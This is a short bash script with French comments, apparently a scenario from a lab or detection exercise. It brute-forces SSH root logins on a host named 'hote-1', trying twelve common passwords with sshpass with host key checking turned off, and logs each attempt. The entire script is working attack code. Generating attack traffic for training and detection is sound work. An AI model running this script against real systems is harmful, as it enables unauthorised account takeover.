#!/bin/bash
# Scénario 1 : force brute SSH sur hote-1.
# L'attaquant essaie 12 mots de passe courants pour le compte root.

for mdp in 123456 password admin root toor azerty qwerty 111111 letmein soleil maroc2026 motdepasse; do
  if sshpass -p "$mdp" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR \
       root@hote-1 true 2>/dev/null; then
    echo "$(date +%T)  root / $mdp  -> connexion réussie"
  else
    echo "$(date +%T)  root / $mdp  -> refusé"
  fi
done
